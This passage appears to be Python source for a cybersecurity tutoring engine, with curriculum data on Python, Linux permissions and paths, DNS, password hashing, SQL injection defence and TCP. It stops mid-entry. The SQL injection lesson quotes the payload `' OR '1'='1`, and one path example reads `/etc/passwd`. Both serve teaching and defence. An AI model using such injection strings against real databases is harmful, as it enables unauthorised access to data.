"""Adaptive Teaching Engine for MyCyberAI.

Provides:
1. Conversation continuity across turns (topic_root, sub-concepts, 'x.x', 'explain again', 'go back').
2. Sub-concept preservation (e.g. 'I don't understand self' preserves 'Python classes').
3. Adaptive explanation levels (beginner, intermediate, advanced) with dynamic leveling on confusion/understanding.
4. 7-stage teaching progression (introduce, explain, example, comprehension_check, adapt, practice, mastery).
5. Stateful diagnostic troubleshooting (remembers OS, attempted command, error, past steps; never repeats failed commands).
6. Platform and environment boundary enforcement (Windows vs Linux vs Android vs Kali, simulation vs execution).
7. Evidence-based verification integration.
"""
from dataclasses import dataclass, field
import contextlib
from contextlib import contextmanager
from enum import Enum
import json
import os
from pathlib import Path
import re
import sqlite3
import time
from typing import Any, Dict, List, Optional, Set, Tuple, Union


class TeachingLevel(str, Enum):
    BEGINNER = "beginner"
    INTERMEDIATE = "intermediate"
    ADVANCED = "advanced"


class ProgressionStage(str, Enum):
    INTRODUCE = "introduce"
    EXPLAIN = "explain"
    EXAMPLE = "example"
    COMPREHENSION_CHECK = "comprehension_check"
    PRACTICE = "practice"
    MASTERY = "mastery"


@dataclass
class SubConceptData:
    name: str
    parent_topic: str
    title: str
    analogy: str
    explanation: str
    example_code: str
    comprehension_question: str
    expected_answer: str
    hints: List[str]


@dataclass
class TopicCurriculum:
    topic_id: str
    title: str
    category: str
    analogy: str
    beginner_explanation: str
    intermediate_explanation: str
    advanced_explanation: str
    default_example: str
    sub_concepts: Dict[str, SubConceptData] = field(default_factory=dict)
    comprehension_question: str = ""
    expected_answer: str = ""
    secondary_analogy: str = ""
    secondary_example: str = ""
    tertiary_analogy: str = ""
    tertiary_example: str = ""


# =====================================================================================
# 1. Comprehensive Sub-Concept & Curriculum Knowledge Base
# =====================================================================================

PYTHON_CLASSES_CURRICULUM = TopicCurriculum(
    topic_id="python_classes",
    title="Python Classes & Object-Oriented Programming",
    category="Python Programming",
    analogy=(
        "Think of a Python class as a cookie cutter, an architectural blueprint, or a recipe: "
        "the cookie cutter or recipe itself is not a cookie—it is the template. "
        "When you press it into dough or follow the recipe, you create individual cookies or dishes (objects/instances). "
        "Each cookie has the exact same shape (methods), but each can have different frosting or sprinkles (attributes/data)."
    ),
    beginner_explanation=(
        "In Python, a class is a blueprint for creating objects. Objects bundle together data (variables called attributes) "
        "and functions that operate on that data (called methods). This keeps your code organized and reusable."
    ),
    intermediate_explanation=(
        "Classes define object types via the `class` keyword. When instantiated, Python invokes `__new__` to allocate the object "
        "and `__init__` to initialize instance attributes bound to `self`. Methods are bound to the instance, passing `self` implicitly."
    ),
    advanced_explanation=(
        "Python classes are instances of `type` (metaclasses). Attribute resolution follows the C3 Linearization Method Resolution Order (MRO). "
        "Methods use the descriptor protocol (`__get__`) to bind functions to instances at runtime. Dunder slots (`__slots__`) can optimize memory layout."
    ),
    default_example=(
        "```python\n"
        "# Define the class (the blueprint)\n"
        "class Cookie:\n"
        "    def __init__(self, flavor, frosting):\n"
        "        self.flavor = flavor        # Attribute unique to this cookie\n"
        "        self.frosting = frosting\n"
        "\n"
        "    def describe(self):\n"
        "        return f\"A {self.flavor} cookie with {self.frosting} frosting.\"\n"
        "\n"
        "# Create two distinct objects (instances)\n"
        "cookie1 = Cookie(\"chocolate chip\", \"vanilla\")\n"
        "cookie2 = Cookie(\"oatmeal\", \"caramel\")\n"
        "\n"
        "print(cookie1.describe())  # Output: A chocolate chip cookie with vanilla frosting.\n"
        "print(cookie2.describe())  # Output: A oatmeal cookie with caramel frosting.\n"
        "```"
    ),
    comprehension_question="Comprehension Check: If you have a class called `Dog`, what is the relationship between `Dog` and an individual pet named `rover = Dog()`?",
    expected_answer="blueprint and instance",
    secondary_analogy=(
        "A factory stamping mold and the cars it produces: the mold (class) defines the chassis, doors, and engine layout, "
        "while each stamped vehicle rolling off the line (instance/object) gets its own distinct VIN number and paint color."
    ),
    secondary_example=(
        "```python\n"
        "# Define the class template\n"
        "class Dog:\n"
        "    def __init__(self, name, breed):\n"
        "        self.name = name    # 'self' binds this name to this specific dog\n"
        "        self.breed = breed\n"
        "\n"
        "    def speak(self):\n"
        "        return f\"{self.name} says woof!\"\n"
        "\n"
        "# Create an individual object (instance)\n"
        "rover = Dog(\"Rover\", \"Golden Retriever\")\n"
        "print(rover.speak())  # Output: Rover says woof!\n"
        "```"
    ),
    tertiary_analogy=(
        "A rubber stamp and ink prints on paper: the rubber stamp is the class, and each unique stamp mark on paper is an object instance."
    ),
    tertiary_example=(
        "```python\n"
        "class LightSwitch:\n"
        "    def __init__(self):\n"
        "        self.is_on = False\n"
        "\n"
        "    def toggle(self):\n"
        "        self.is_on = not self.is_on\n"
        "\n"
        "lamp = LightSwitch()\n"
        "lamp.toggle()\n"
        "print(lamp.is_on)  # Output: True\n"
        "```"
    ),
    sub_concepts={
        "self": SubConceptData(
            name="self",
            parent_topic="python_classes",
            title="The 'self' Parameter in Python Classes",
            analogy=(
                "Going back to our cookie cutter analogy: when a cookie is baked, `self` is how that specific cookie refers to itself! "
                "If cookie1 is chocolate chip and cookie2 is oatmeal, cookie1 says: 'My flavor is chocolate' (`self.flavor = 'chocolate'`). "
                "Without `self`, Python would not know which cookie on the tray you are trying to frost!"
            ),
            explanation=(
                "`self` represents the specific instance of the class being created or modified. "
                "Whenever you call `cookie1.describe()`, Python automatically passes `cookie1` as the first argument (`self`). "
                "This allows the method to access `cookie1`'s own attributes."
            ),
            example_code=(
                "```python\n"
                "class Cookie:\n"
                "    def __init__(self, flavor):\n"
                "        # 'self.flavor' attaches 'flavor' to THIS specific cookie instance\n"
                "        self.flavor = flavor\n"
                "\n"
                "    def show_self(self):\n"
                "        # 'self' refers directly to whichever object called this method\n"
                "        print(f\"I am this specific cookie object: {self}\")\n"
                "        print(f\"My flavor is: {self.flavor}\")\n"
                "\n"
                "# When we create cookie1, 'self' inside __init__ refers to cookie1\n"
                "cookie1 = Cookie(\"chocolate chip\")\n"
                "cookie2 = Cookie(\"oatmeal\")\n"
                "\n"
                "cookie1.show_self()  # Prints: My flavor is: chocolate chip\n"
                "cookie2.show_self()  # Prints: My flavor is: oatmeal\n"
                "```"
            ),
            comprehension_question="Comprehension Check: If we run `cookie2 = Cookie('oatmeal')`, what value will `cookie2.flavor` hold when accessed?",
            expected_answer="oatmeal",
            hints=["Look at the argument passed into `Cookie('oatmeal')`", "The `self.flavor` attribute takes whatever flavor string is passed in."]
        ),
        "init": SubConceptData(
            name="__init__",
            parent_topic="python_classes",
            title="The __init__ Constructor Method",
            analogy="The assembly line worker who puts the initial parts together the moment an item is manufactured.",
            explanation="`__init__` is Python's constructor method, automatically called when a new instance is created to set initial state.",
            example_code="def __init__(self, name):\n    self.name = name",
            comprehension_question="Comprehension Check: Does `__init__` run automatically when you create a new class instance?",
            expected_answer="yes",
            hints=["Yes, Python executes __init__ during instantiation."]
        ),
        "methods": SubConceptData(
            name="methods",
            parent_topic="python_classes",
            title="Instance Methods",
            analogy="Abilities or actions that an object can perform, like a car driving or honking.",
            explanation="Methods are functions defined inside a class that take `self` as their first parameter to operate on instance data.",
            example_code="def drive(self):\n    return f'{self.name} is driving!'",
            comprehension_question="Comprehension Check: What parameter must instance methods include as their first argument in Python?",
            expected_answer="self",
            hints=["The parameter representing the instance."]
        ),
        "inheritance": SubConceptData(
            name="inheritance",
            parent_topic="python_classes",
            title="Class Inheritance",
            analogy="A child inheriting traits from parents, or a sports car inheriting base features from a generic vehicle blueprint.",
            explanation="Inheritance allows a child class to inherit attributes and methods from a parent class, overriding or extending them.",
            example_code="class Car(Vehicle):\n    pass",
            comprehension_question="Comprehension Check: What keyword or syntax enables a child class to call a parent class method in Python?",
            expected_answer="super",
            hints=["The super() function."]
        )
    }
)

PYTHON_VARIABLES_CURRICULUM = TopicCurriculum(
    topic_id="python_variables",
    title="Python Variables & Name Binding",
    category="Python Fundamentals",
    analogy=(
        "Think of a variable as a labeled sticky note attached to an item. "
        "The label has a name (such as `age`), and it points to a value (such as `7`). "
        "Writing `age = 7` creates the label and points it at that number."
    ),
    beginner_explanation=(
        "In Python, a variable is a friendly name assigned to a value in memory. "
        "You create a variable using the assignment operator `=`. Variables must be assigned before they are referenced."
    ),
    intermediate_explanation=(
        "Variables in Python are name bindings to object references, not typed storage boxes. "
        "Evaluating an identifier that has not been bound in local, enclosing, or global scope raises a NameError."
    ),
    advanced_explanation=(
        "Name resolution adheres to the LEGB rule. Bytecode instructions `LOAD_FAST` and `STORE_FAST` access local variable slots "
        "indexed directly in the PyCodeObject's `co_varnames` tuple."
    ),
    default_example=(
        "```python\n"
        "# Assign the value 7 to the variable 'age'\n"
        "age = 7\n"
        "print(age)  # Output: 7\n"
        "```"
    ),
    comprehension_question="Comprehension Check: If you write `age = 7`, what value does the variable name `age` hold?",
    expected_answer="7",
    secondary_analogy=(
        "A mailbox labeled with a resident's name: the box label is 'age', and inside you place the number 7. "
        "Anyone checking the box by name sees the number 7."
    ),
    secondary_example=(
        "```python\n"
        "# Define the variable first, then use it\n"
        "status = 'active'\n"
        "print(f\"User status: {status}\")\n"
        "```"
    ),
    tertiary_analogy="Attaching a name tag to a jacket: the tag is the identifier, the jacket is the value.",
    tertiary_example=(
        "```python\n"
        "port = 443\n"
        "print(port)\n"
        "```"
    ),
    sub_concepts={
        "name_error": SubConceptData(
            name="name_error",
            parent_topic="python_variables",
            title="NameError in Python",
            analogy="Trying to look up a contact in your phone before you have added their number.",
            explanation="A NameError occurs when code attempts to access a variable name before assigning a value to it in the current scope.",
            example_code="# Correct: assign first before printing\nage = 7\nprint(age)",
            comprehension_question="Comprehension Check: What causes a NameError in Python?",
            expected_answer="variable not defined",
            hints=["Using a variable before assigning a value to it."]
        )
    }
)

PYTHON_LISTS_CURRICULUM = TopicCurriculum(
    topic_id="python_lists",
    title="Python Lists & Ordered Sequences",
    category="Python Fundamentals",
    analogy=(
        "Think of an organizer tray with numbered slots starting at 0. "
        "You can place items in the slots, add new items, remove them, or rearrange them at any time."
    ),
    beginner_explanation=(
        "In Python, lists are ordered, mutable collections of items written in square brackets `[1, 2, 3]`. "
        "Because lists are mutable, you can change their contents in place after creation."
    ),
    intermediate_explanation=(
        "Lists are dynamically resized arrays storing object references. Access by index is O(1). "
        "Lists are mutable, unlike tuples which are immutable."
    ),
    advanced_explanation=(
        "CPython implements `PyListObject` as an array of `PyObject*` pointers with over-allocation growth patterns "
        "that provide amortized O(1) appends while minimizing realloc overhead."
    ),
    default_example=(
        "```python\n"
        "# Create a mutable list\n"
        "fruits = ['apple', 'banana', 'cherry']\n"
        "fruits.append('orange')\n"
        "print(fruits[0])  # Output: apple\n"
        "```"
    ),
    comprehension_question="Comprehension Check: Are Python lists mutable (changeable) or immutable?",
    expected_answer="mutable",
    secondary_analogy=(
        "A shopping list on a whiteboard: you can add items to the bottom, erase an item you already bought, "
        "or replace an item with something else without getting a new whiteboard."
    ),
    secondary_example=(
        "```python\n"
        "# Working with an ordered list of IP addresses\n"
        "targets = ['192.168.1.1', '10.0.0.1']\n"
        "targets.append('172.16.0.1')  # Add a new target\n"
        "print(f\"Target count: {len(targets)}\")\n"
        "print(f\"First target: {targets[0]}\")\n"
        "```"
    ),
    tertiary_analogy="A train of cargo cars: car 0 is the engine tender, car 1 carries goods, and new cars can be hitched on anytime.",
    tertiary_example=(
        "```python\n"
        "ports = [80, 443]\n"
        "ports[0] = 8080  # Mutate first item in place\n"
        "print(ports)\n"
        "```"
    ),
    sub_concepts={
        "indexing": SubConceptData(
            name="indexing",
            parent_topic="python_lists",
            title="List Indexing",
            analogy="Apartment unit numbers: the ground floor first unit is number 0.",
            explanation="Python list indexes are zero-based: `items[0]` accesses the first item.",
            example_code="items = ['first', 'second']\nprint(items[0])",
            comprehension_question="Comprehension Check: What index number accesses the first item in a Python list?",
            expected_answer="0",
            hints=["Python uses zero-based indexing."]
        )
    }
)

LINUX_PERMISSIONS_CURRICULUM = TopicCurriculum(
    topic_id="linux_permissions",
    title="Linux Permissions & Least Privilege Access Control",
    category="Linux Security",
    analogy=(
        "Think of a keycard access system for an office building: "
        "Visitors can only enter the lobby (read), employees can access meeting rooms (read/write), "
        "and only building facilities staff can rewire the electrical closets (execute/admin)."
    ),
    beginner_explanation=(
        "Linux controls file access using Discretionary Access Control (DAC). "
        "Every file has an owner (User), a group of colleagues (Group), and the general public (Others). "
        "Each category can have Read (r), Write (w), and Execute (x) permissions."
    ),
    intermediate_explanation=(
        "Mode bits represent permission triads (User/Group/Others) in octal notation (r=4, w=2, x=1). "
        "Permissions are enforced by kernel VFS checks against the process's effective UID/GID. "
        "Special bits include setuid (4000), setgid (2000), and sticky bit (1000)."
    ),
    advanced_explanation=(
        "Standard DAC only checks UID/GID bits. Modern Linux layers Linux Capabilities (fine-grained root privileges), "
        "filesystem mount options (nosuid, noexec), and Linux Security Modules (SELinux / AppArmor MAC policies) "
        "on top of standard DAC."
    ),
    default_example=(
        "```bash\n"
        "# View permissions of a script:\n"
        "ls -l test.sh\n"
        "-rwxr-xr-- 1 jayson dev 4096 Nov 13 10:00 test.sh\n"
        "# - User (jayson) has rwx (read, write, execute)\n"
        "# - Group (dev) has r-x (read, execute)\n"
        "# - Others has r-- (read only)\n"
        "\n"
        "# Change permissions to read/write for owner, read-only for group:\n"
        "chmod 640 test.sh\n"
        "```"
    ),
    comprehension_question="Comprehension Check: What numeric value represents 'read' permission in octal notation?",
    expected_answer="4",
    secondary_analogy="A color-coded badge: red badge (read=4), blue badge (write=2), green badge (execute=1). Combining badges adds their numbers together (4+2=6).",
    secondary_example=(
        "```bash\n"
        "# Set owner read/write, group read, others nothing:\n"
        "chmod 640 secret.txt\n"
        "ls -l secret.txt  # -rw-r----- 1 user group 128 Nov 13 12:00 secret.txt\n"
        "```"
    ),
    tertiary_analogy="A security desk clipboard checking visitors: each person gets only the specific door passes they need.",
    tertiary_example="chmod 700 private_keys/",
    sub_concepts={
        "chmod": SubConceptData(
            name="chmod",
            parent_topic="linux_permissions",
            title="The `chmod` Command (Change Mode)",
            analogy="Changing the keycard permissions on a physical lock.",
            explanation="`chmod` modifies read, write, and execute bits for user, group, and others using symbolic or octal syntax.",
            example_code="chmod 750 secure_script.sh",
            comprehension_question="Comprehension Check: In octal `chmod 750`, what access does 'Others' (the last digit 0) have?",
            expected_answer="none",
            hints=["0 means no read, no write, and no execute."]
        ),
        "least_privilege": SubConceptData(
            name="least_privilege",
            parent_topic="linux_permissions",
            title="The Principle of Least Privilege",
            analogy="Giving a contractor a badge that only opens the room they need to paint, rather than the master building key.",
            explanation="Users and services must only be granted the minimum permissions necessary to perform their duty. Never `chmod 777`.",
            example_code="# Instead of chmod 777, grant only necessary access:\nchmod 640 sensitive_config.json",
            comprehension_question="Comprehension Check: Why is `chmod 777` dangerous on production servers?",
            expected_answer="allows anyone to modify or execute",
            hints=["777 gives full read, write, and execute access to all users on the system."]
        )
    }
)

LINUX_PATHS_CURRICULUM = TopicCurriculum(
    topic_id="linux_paths",
    title="Linux Absolute & Relative Paths",
    category="Linux Fundamentals",
    analogy=(
        "An absolute path is your full postal address starting from Earth (`/home/user/notes.txt`); "
        "a relative path is directions from where you are standing right now (`./notes.txt` or `../folder`)."
    ),
    beginner_explanation=(
        "In Linux, an absolute path always starts at the root directory `/`. "
        "A relative path starts from your current working directory (`.`)."
    ),
    intermediate_explanation=(
        "Path resolution traverses the VFS directory tree. `.` refers to the current directory, `..` refers to the parent directory. "
        "Symlinks are traversed unless `-P` is specified."
    ),
    advanced_explanation=(
        "Kernel pathname lookup in `fs/namei.c` utilizes the dentry and inode caches. "
        "Restricted path lookups (such as `RESOLVE_BENEATH` with openat2) defend against path traversal race conditions."
    ),
    default_example=(
        "```bash\n"
        "# Absolute path starting at root:\n"
        "cat /etc/passwd\n"
        "\n"
        "# Relative path starting at current directory:\n"
        "pwd              # Shows /home/user\n"
        "cat ./notes.txt  # Accesses /home/user/notes.txt\n"
        "```"
    ),
    comprehension_question="Comprehension Check: What character does an absolute path in Linux always start with?",
    expected_answer="/",
    secondary_analogy=(
        "Navigating an office building: an absolute path starts from the ground floor lobby (`/Floor3/Room302`), "
        "while a relative path starts from your current desk (`./inbox` or `../break_room`)."
    ),
    secondary_example=(
        "```bash\n"
        "# Working directory: /home/user\n"
        "pwd  # Shows /home/user\n"
        "\n"
        "# Folder structure:\n"
        "# /home/user/\n"
        "# └── Documents/\n"
        "#     └── notes.txt\n"
        "\n"
        "# Relative path from /home/user:\n"
        "cat Documents/notes.txt\n"
        "\n"
        "# Absolute path from root:\n"
        "cat /home/user/Documents/notes.txt\n"
        "```"
    ),
    tertiary_analogy="GPS coordinates (absolute, starting from origin) versus 'take two steps forward' (relative to where you stand).",
    tertiary_example=(
        "```bash\n"
        "# Relative navigation:\n"
        "cd ..            # Move up to parent directory\n"
        "cd Documents     # Move down into Documents\n"
        "```"
    ),
    sub_concepts={
        "relative_path": SubConceptData(
            name="relative_path",
            parent_topic="linux_paths",
            title="Relative Paths in Linux",
            analogy="Giving directions relative to your current location ('go up one flight of stairs').",
            explanation="Relative paths are calculated from your current working directory (`pwd`). `..` moves up to the parent directory.",
            example_code="# Move to parent directory, then into docs:\ncd ../docs",
            comprehension_question="Comprehension Check: What does `..` represent in a Linux relative path?",
            expected_answer="parent directory",
            hints=["Two dots refer to the directory one level above."]
        )
    }
)

NETWORK_DNS_CURRICULUM = TopicCurriculum(
    topic_id="network_dns",
    title="DNS & Network Resolution",
    category="Network Fundamentals",
    analogy=(
        "The contacts directory on your smartphone: you search for a friend's name (like `example.com`), "
        "and the directory looks up their phone number (the machine IP address) so your device knows who to call."
    ),
    beginner_explanation=(
        "The Domain Name System (DNS) translates human-friendly hostnames (like example.com) into machine-routable IP addresses. "
        "By default, standard DNS queries are unencrypted cleartext sent over UDP port 53."
    ),
    intermediate_explanation=(
        "Resolution involves a client stub contacting a recursive resolver, which queries root, TLD, and authoritative nameservers. "
        "Standard DNS does not encrypt traffic; encryption requires DoH (DNS over HTTPS) or DoT (DNS over TLS)."
    ),
    advanced_explanation=(
        "DNSSEC uses public-key cryptography to authenticate DNS responses via RRSIG and DNSKEY records, preventing cache poisoning. "
        "However, DNSSEC validates integrity, not confidentiality."
    ),
    default_example=(
        "```bash\n"
        "# Query DNS records for a domain:\n"
        "dig example.com +short\n"
        "# or\n"
        "nslookup example.com\n"
        "```"
    ),
    comprehension_question="Comprehension Check: Does standard DNS encrypt your queries between your computer and websites by default?",
    expected_answer="no",
    secondary_analogy=(
        "A phone book operator: you ask for the organization name (`example.com`), and the operator gives you their exact telephone number (`93.184.216.34`)."
    ),
    secondary_example=(
        "```bash\n"
        "# Query a specific public DNS resolver directly:\n"
        "dig @1.1.1.1 example.com +short\n"
        "```"
    ),
    tertiary_analogy="A GPS address search bar: you type 'Central Park' and it translates it into exact latitude and longitude coordinates.",
    tertiary_example=(
        "```bash\n"
        "# Inspect configured local nameserver:\n"
        "cat /etc/resolv.conf\n"
        "```"
    ),
    sub_concepts={
        "resolver": SubConceptData(
            name="resolver",
            parent_topic="network_dns",
            title="The DNS Recursive Resolver",
            analogy="A helpful concierge who takes your inquiry and calls all the directory desks to find the exact address for you.",
            explanation="A recursive resolver queries root, TLD, and authoritative nameservers on behalf of client stubs to find the IP address.",
            example_code="# Inspect configured resolver on Linux:\ncat /etc/resolv.conf",
            comprehension_question="Comprehension Check: What does a DNS resolver look up and return to the client?",
            expected_answer="IP address",
            hints=["The resolver returns the numerical network address."]
        )
    }
)

PASSWORD_HASHING_CURRICULUM = TopicCurriculum(
    topic_id="password_hashing",
    title="Password Hashing & Cryptographic Digests",
    category="Cryptography & Authentication",
    analogy=(
        "A food blender: you can easily blend fruits into a unique smoothie, but you cannot un-blend the smoothie back into whole fruits. "
        "A hash is strictly a one-way mathematical fingerprint."
    ),
    beginner_explanation=(
        "Password hashing transforms a plaintext password into a fixed-length string of bytes called a digest. "
        "Hashing is strictly one-way: a hash cannot be decrypted with a key because no decryption key exists."
    ),
    intermediate_explanation=(
        "Modern password hashing uses memory-hard algorithms like Argon2id (requiring significant RAM to defend against parallel ASIC/GPU attacks) "
        "or CPU work-factored algorithms like bcrypt and PBKDF2. A salt ensures identical passwords yield distinct digests, defeating precomputed rainbow tables."
    ),
    advanced_explanation=(
        "Cryptographic hashes must satisfy pre-image resistance, second pre-image resistance, and collision resistance. "
        "Fast general-purpose hashes (SHA-256) are vulnerable to hardware acceleration unless parameterized with massive work factors."
    ),
    default_example=(
        "```python\n"
        "import hashlib\n"
        "# NOTE: SHA-256 illustrates the concept of a one-way cryptographic digest.\n"
        "# In production, NEVER use fast hashes like SHA-256 or MD5 for passwords!\n"
        "# Use salted memory-hard algorithms like Argon2id or bcrypt.\n"
        "digest = hashlib.sha256(b'demonstration_only').hexdigest()\n"
        "print(f\"SHA-256 Digest: {digest}\")\n"
        "```"
    ),
    comprehension_question="Comprehension Check: Can a password hash be decrypted with an encryption key?",
    expected_answer="no",
    secondary_analogy=(
        "A luggage tag (salt) attached to a bag before checking in: even if two passengers check identical bags, "
        "each luggage tag has a unique random number, so precomputed tag databases cannot match them."
    ),
    secondary_example=(
        "```python\n"
        "import hashlib, os\n"
        "# Demonstrating salt with a cryptographic digest\n"
        "# In production, use Argon2id or bcrypt!\n"
        "salt = os.urandom(16)\n"
        "password = b\"correct_horse_battery\"\n"
        "# Salt + password hashed together\n"
        "digest = hashlib.sha256(salt + password).hexdigest()\n"
        "print(f\"Unique Salt: {salt.hex()[:8]}...\")\n"
        "print(f\"Salted Digest: {digest}\")\n"
        "```"
    ),
    tertiary_analogy="A paper shredder: shredding a document is fast and one-way; reassembling the shreds without immense work is computationally intractable.",
    tertiary_example=(
        "```python\n"
        "# Verifying a password: re-hash input with the stored salt and compare digests\n"
        "input_attempt = b\"correct_horse_battery\"\n"
        "attempt_digest = hashlib.sha256(salt + input_attempt).hexdigest()\n"
        "is_valid = (attempt_digest == digest)\n"
        "print(f\"Password matches: {is_valid}\")\n"
        "```"
    ),
    sub_concepts={
        "salt": SubConceptData(
            name="salt",
            parent_topic="password_hashing",
            title="Cryptographic Salt",
            analogy="A unique public identifier or nonce added to each password: like stamping each luggage tag with a unique random number so identical passwords never produce the same digest.",
            explanation="A salt is unique, public random data added to each password before hashing to ensure identical passwords produce different hash digests, completely defeating precomputed rainbow tables.",
            example_code="import os, hashlib\nsalt = os.urandom(16)\nhash_val = hashlib.scrypt(b'pwd', salt=salt, n=16384, r=8, p=1)",
            comprehension_question="Comprehension Check: Why is a unique salt added to each password before hashing?",
            expected_answer="defeats rainbow tables",
            hints=["It ensures identical passwords produce different digests."]
        )
    }
)

SQL_INJECTION_CURRICULUM = TopicCurriculum(
    topic_id="sql_injection",
    title="SQL Injection Prevention & Parameterization",
    category="Web Application Security",
    analogy=(
        "Think of a bank deposit slip with structured boxes for 'Account Number' and 'Amount'. "
        "The teller reads only the number in the box as data. "
        "If an attacker writes 'Transfer all money to me' in the amount box, a secure bank treats it as invalid text, not a bank transfer command!"
    ),
    beginner_explanation=(
        "SQL Injection occurs when user input is mistakenly treated as SQL code by the database. "
        "By inserting special characters like `' OR '1'='1`, an attacker changes the query logic."
    ),
    intermediate_explanation=(
        "Defensive mitigation requires prepared statements with parameterized queries. "
        "The database engine compiles the SQL query structure first, and then binds user input as literal data values, "
        "preventing the interpreter from executing input as code."
    ),
    advanced_explanation=(
        "Dynamic SQL concatenation allows AST manipulation in the SQL parser. "
        "Even with WAF filters, encoding tricks or second-order injection can bypass naive input sanitization. "
        "True defensive posture combines parameterized ORMs, principle of least privilege on database accounts, and strict type constraints."
    ),
    default_example=(
        "```python\n"
        "# VULNERABLE: String concatenation\n"
        "# query = f\"SELECT * FROM users WHERE username = '{user_input}'\"\n"
        "\n"
        "# SECURE: Parameterized query (Prepared Statement)\n"
        "cursor.execute(\n"
        "    \"SELECT id, username, email FROM users WHERE username = ?\",\n"
        "    (user_input,)\n"
        ")\n"
        "```"
    ),
    comprehension_question="Comprehension Check: How do parameterized queries prevent SQL injection?",
    expected_answer="separates query code from data",
    secondary_analogy=(
        "A postal envelope with dedicated clear address windows: the mail carrier reads only what shows through the address window as destination coordinates, "
        "never interpreting notes inside the envelope as instructions to redirect the mail truck."
    ),
    secondary_example=(
        "```python\n"
        "# Using parameterized queries with sqlite3\n"
        "import sqlite3\n"
        "conn = sqlite3.connect(':memory:')\n"
        "cursor = conn.cursor()\n"
        "cursor.execute('CREATE TABLE users (id INT, role TEXT)')\n"
        "\n"
        "# Safe parameter binding: 'role' is treated strictly as data\n"
        "user_role = 'analyst'\n"
        "cursor.execute('SELECT * FROM users WHERE role = ?', (user_role,))\n"
        "```"
    ),
    tertiary_analogy="A luggage scan conveyor: passenger baggage is transported separately and inspected as cargo, never entering the aircraft cockpit.",
    tertiary_example=(
        "```python\n"
        "# Safe ORM lookup\n"
        "user = session.query(User).filter_by(username=user_input).first()\n"
        "```"
    ),
    sub_concepts={
        "parameterized_queries": SubConceptData(
            name="parameterized_queries",
            parent_topic="sql_injection",
            title="Parameterized Queries (Prepared Statements)",
            analogy="Pre-printing a contract with blank lines: whatever is written on the blank line is strictly treated as a name, never as new contract clauses.",
            explanation="Parameters are sent separately from the SQL statement. The database never parses parameter values as executable SQL syntax.",
            example_code="cursor.execute('SELECT * FROM accounts WHERE id = ?', (account_id,))",
            comprehension_question="Comprehension Check: Does the database compile the SQL statement before or after parameter values are supplied?",
            expected_answer="before",
            hints=["The SQL template is compiled first into an execution plan."]
        )
    }
)

PYTHON_LOOPS_CURRICULUM = TopicCurriculum(
    topic_id="python_loops",
    title="Python Loops & Iteration",
    category="Python Fundamentals",
    analogy=(
        "An assembly line inspector picking up and examining each manufactured part in a container one by one "
        "until the container is empty."
    ),
    beginner_explanation=(
        "In Python, loops repeat actions automatically. A `for` loop iterates through each item in a sequence (like a list), "
        "while a `while` loop continues running as long as a condition remains true."
    ),
    intermediate_explanation=(
        "Python `for` loops consume the iterator protocol (`__iter__` and `__next__`). "
        "Comprehensions build new sequences efficiently, avoiding explicit loop overhead."
    ),
    advanced_explanation=(
        "Iterators yield values lazily to minimize memory footprints. "
        "Generators implement suspension via frame objects, maintaining local variable state between yields."
    ),
    default_example=(
        "```python\n"
        "# For loop iterating through a list of port numbers\n"
        "ports = [22, 80, 443]\n"
        "for port in ports:\n"
        "    print(f\"Scanning port: {port}\")\n"
        "```"
    ),
    comprehension_question="Comprehension Check: What keyword begins a loop over each item in a Python list or sequence?",
    expected_answer="for",
    secondary_analogy="A mail carrier delivering a letter to each house along a street in order.",
    secondary_example=(
        "```python\n"
        "# While loop with a counter\n"
        "count = 1\n"
        "while count <= 3:\n"
        "    print(f\"Attempt {count}\")\n"
        "    count += 1\n"
        "```"
    ),
    tertiary_analogy="Ticking off items on a grocery shopping checklist.",
    tertiary_example=(
        "```python\n"
        "for char in \"CYBER\":\n"
        "    print(char)\n"
        "```"
    ),
    sub_concepts={
        "for_loop": SubConceptData(
            name="for_loop",
            parent_topic="python_loops",
            title="The Python For Loop",
            analogy="Stepping through a line of people and greeting each person in order.",
            explanation="A for loop iterates over elements of an iterable sequence: `for item in items:`.",
            example_code="for item in ['a', 'b']:\n    print(item)",
            comprehension_question="Comprehension Check: What keyword begins a loop over an iterable in Python?",
            expected_answer="for",
            hints=["The for keyword."]
        )
    }
)

DNS_CACHING_CURRICULUM = TopicCurriculum(
    topic_id="dns_caching",
    title="DNS Caching & TTL Expiration",
    category="Network Fundamentals",
    analogy=(
        "A sticky note by your telephone with your favorite restaurant's number so you don't have to call "
        "directory assistance every single time you want to order."
    ),
    beginner_explanation=(
        "DNS caching temporarily saves previous DNS lookups in local memory so your computer does not need "
        "to query remote nameservers repeatedly for frequently visited sites."
    ),
    intermediate_explanation=(
        "Records are cached according to their Time-To-Live (TTL) value set by authoritative nameservers. "
        "Once TTL expires, resolvers must perform a fresh query."
    ),
    advanced_explanation=(
        "Cache poisoning (Kaminsky attacks) inject forged resource records into resolver caches. "
        "DNSSEC validation and query source port randomization mitigate cache poisoning."
    ),
    default_example=(
        "```bash\n"
        "# View cached DNS entries on Linux systemd-resolved:\n"
        "resolvectl statistics\n"
        "# Flush the local cache:\n"
        "resolvectl flush-caches\n"
        "```"
    ),
    comprehension_question="Comprehension Check: What DNS record parameter determines how many seconds a record remains valid in cache?",
    expected_answer="TTL",
    secondary_analogy="Keeping a bookmark in a book to avoid searching the table of contents again.",
    secondary_example=(
        "```bash\n"
        "# Inspect TTL (seconds remaining in cache) via dig:\n"
        "dig example.com +noall +answer\n"
        "```"
    ),
    tertiary_analogy="A quick-dial speed button on a telephone.",
    tertiary_example="systemd-resolve --status",
    sub_concepts={
        "ttl": SubConceptData(
            name="ttl",
            parent_topic="dns_caching",
            title="Time-To-Live (TTL)",
            analogy="An expiration date stamped on milk: after the date passes, you must get a fresh carton.",
            explanation="TTL specifies how many seconds a DNS record may be cached before querying the authoritative nameserver again.",
            example_code="dig example.com +ttl",
            comprehension_question="Comprehension Check: What does TTL stand for in DNS records?",
            expected_answer="Time To Live",
            hints=["Time To Live."]
        )
    }
)

NETWORK_TCP_CURRICULUM = TopicCurriculum(
    topic_id="network_tcp",
    title="TCP Handshake & Connection-Oriented Networking",
    category="Network Fundamentals",
    analogy=(
        "A formal telephone call: you say hello (SYN), the other person answers and asks if you hear them (SYN-ACK), "
        "and you confirm you hear them (ACK) before discussing private details."
    ),
    beginner_explanation=(
        "TCP (Transmission Control Protocol) is a connection-oriented transport protocol that establishes a reliable byte stream "
        "between two hosts using a 3-way handshake (SYN, SYN-ACK, ACK). It guarantees reliable, ordered byte delivery."
    ),
    intermediate_explanation=(
        "TCP sequence and acknowledgment numbers guarantee in-order delivery and detect dropped packets. "
